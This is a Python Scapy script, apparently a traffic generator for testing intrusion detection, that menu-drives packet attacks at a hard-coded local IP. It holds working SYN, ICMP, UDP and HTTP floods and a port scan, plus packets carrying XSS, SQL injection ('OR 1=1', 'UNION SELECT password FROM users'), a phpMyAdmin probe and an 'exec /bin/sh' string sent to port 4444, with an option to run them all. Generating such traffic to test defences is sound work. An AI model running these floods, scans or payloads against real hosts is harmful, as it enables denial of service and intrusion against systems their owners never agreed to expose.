from scapy.all import IP, TCP, UDP, ICMP, Raw, sendp, Ether
import random
import time

TARGET_IP = "192.168.1.9" 

# ================= COMMON FUNCTION =================
def send_attack(name, packet, count=200):
    print(f"\n Running {name}...\n")
    sendp(packet, count=count, inter=0.001, verbose=False)
    print(f"{name} Completed\n")


# ================= ATTACK DEFINITIONS =================

def ddos_tcp():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(flags="S", dport=80)
    send_attack("DDoS TCP", pkt)

def ddos_icmp():
    pkt = Ether()/IP(dst=TARGET_IP)/ICMP()
    send_attack("DDoS ICMP", pkt)

def ddos_udp():
    pkt = Ether()/IP(dst=TARGET_IP)/UDP(dport=random.randint(1,65535))
    send_attack("DDoS UDP", pkt)

def http_flood():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=80, flags="PA")/Raw(
        load="GET / HTTP/1.1\r\nHost: test\r\n\r\n"
    )
    sendp(pkt, count=300, inter=0.001)

def port_scan():
    print("\n Running Port Scan...\n")
    for port in range(20, 200):
        pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=port, flags="S")
        sendp(pkt, verbose=False)
    print(" Port Scan Completed\n")

def xss():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=80, flags="PA")/Raw(
        load="GET /?q=<script>alert(1)</script> HTTP/1.1\r\n\r\n"
    )
    send_attack("XSS Attack", pkt)

def sql_injection():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=80, flags="PA")/Raw(
        load="GET /?id=' OR 1=1 -- HTTP/1.1\r\n\r\n"
    )
    send_attack("SQL Injection", pkt)

def brute_force():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=80, flags="PA")/Raw(
        load="POST /login HTTP/1.1\r\nContent-Length: 20\r\n\r\nuser=admin&pw=123"
    )
    send_attack("Brute Force", pkt)

def upload():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=80, flags="PA")/Raw(
        load="POST /upload HTTP/1.1\r\n\r\n" + "A"*500
    )
    send_attack("Upload Attack", pkt)

def malware():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=445)/Raw(
        load="ENCRYPT_FILE_REQUEST"
    )
    send_attack("Malware", pkt)

def backdoor():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=4444)/Raw(
        load="exec /bin/sh"
    )
    send_attack("Backdoor", pkt)

def recon():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=80, flags="PA")/Raw(
        load="GET /phpmyadmin HTTP/1.1\r\n\r\n"
    )
    send_attack("Reconnaissance", pkt)

def new_attack_variant():
    pkt = Ether()/IP(dst=TARGET_IP)/TCP(dport=80, flags="PA")/Raw(
        load="GET /?id=1 UNION SELECT password FROM users HTTP/1.1\r\n\r\n"
    )
    sendp(pkt, count=200, inter=0.001)

# ================= MENU =================

attacks = {
    1: ("DDoS TCP", ddos_tcp),
    2: ("DDoS ICMP", ddos_icmp),
    3: ("DDoS UDP", ddos_udp),
    4: ("HTTP Flood", http_flood),
    5: ("Port Scan", port_scan),
    6: ("XSS", xss),
    7: ("SQL Injection", sql_injection),
    8: ("Brute Force", brute_force),
    9: ("Upload", upload),
    10: ("Malware", malware),
    11: ("Backdoor", backdoor),
    12: ("Recon", recon),
    13: ("Unknown", new_attack_variant),

}

if __name__ == "__main__":

    print("\n===== ATTACK SIMULATOR =====\n")

    for k, v in attacks.items():
        print(f"{k}. {v[0]}")

    print("0. Run ALL")

    choice = input("\nEnter choice (e.g., 1 or 1,3,5): ")

    if choice.strip() == "0":
        for name, func in attacks.values():
            func()
            time.sleep(1)
    else:
        for c in choice.split(","):
            try:
                idx = int(c.strip())
                if idx in attacks:
                    attacks[idx][1]()
                else:
                    print(f" Invalid: {idx}")
            except:
                print(f"Invalid input: {c}")